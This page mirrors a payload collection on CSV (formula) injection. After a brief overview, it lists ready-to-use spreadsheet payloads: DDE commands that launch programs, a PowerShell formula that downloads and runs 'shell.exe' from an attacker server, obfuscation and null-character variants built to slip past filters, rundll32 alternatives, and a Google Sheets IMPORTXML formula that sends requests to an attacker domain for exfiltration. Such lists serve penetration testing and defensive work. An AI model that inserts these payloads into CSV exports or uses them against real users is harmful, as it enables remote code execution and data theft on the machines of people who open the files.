# CSV Injection

Source page: https://hexbrainai.com/payloads/CSV%20Injection

## Overview

> Many web applications allow the user to download content such as templates for invoices or user settings to a CSV file. Many users choose to open the CSV file in either Excel, Libre Office or Open Office. When a web application does not properly validate the contents of the CSV file, it could lead to contents of a cell or many cells being executed.

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md#csv-injection

## Methodology

CSV Injection, also known as Formula Injection, is a security vulnerability that occurs when untrusted input is included in a CSV file. Any formula can be started with:

text
4 lines
Copy

```
=
+
–
@
```

Basic exploits with
Dynamic Data Exchange
.

- Spawn a calc text 4 lines Copy 1 2 3 4 DDE ("cmd";"/C calc";"!A0")A0 @SUM(1+1)*cmd|' /C calc'!A0 =2+5+cmd|' /C calc'!A0 =cmd|' /C calc'!'A1'
- PowerShell download and execute text Copy =cmd|'/C powershell IEX(wget attacker_server/shell.exe)'!A0
- Prefix obfuscation and command chaining text 3 lines Copy 1 2 3 =AAAA+BBBB-CCCC&"Hello"/12345&cmd|'/c calc.exe'!A =cmd|'/c calc.exe'!A*cmd|'/c calc.exe'!A = cmd|'/c calc.exe'!A
- Using rundll32 instead of cmd text 2 lines Copy 1 2 =rundll32|'URL.dll,OpenURL calc.exe'!A =rundll321234567890abcdefghijklmnopqrstuvwxyz|'URL.dll,OpenURL calc.exe'!A
- Using null characters to bypass dictionary filters. Since they are not spaces, they are ignored when executed. text Copy = C m D | '/ c c al c . e x e ' ! A

Technical details of the above payloads:

- cmd is the name the server can respond to whenever a client is trying to access the server
- /C calc is the file name which in our case is the calc(i.e the calc.exe)
- !A0 is the item name that specifies unit of data that a server can respond when the client is requesting the data

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md#methodology

## Methodology > Google Sheets

Google Sheets allows some additional formulas that are able to fetch remote URLs:

- IMPORTXML (url, xpath_query, locale)
- IMPORTRANGE (spreadsheet_url, range_string)
- IMPORTHTML (url, query, index)
- IMPORTFEED (url, [query], [headers], [num_items])
- IMPORTDATA (url)

So one can test blind formula injection or a potential for data exfiltration with:

text
Copy

```
=IMPORTXML("http://[ATTACKER.DOMAIN.TLD]/csv", "//a/@href")
```

Note: an alert will warn the user a formula is trying to contact an external resource and ask for authorization.

Sources:
- https://support.google.com/docs/answer/3093342?hl=en
- https://support.google.com/docs/answer/3093340
- https://support.google.com/docs/answer/3093339
- https://support.google.com/docs/answer/3093337
- https://support.google.com/docs/answer/3093335
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/CSV%20Injection/README.md#google-sheets
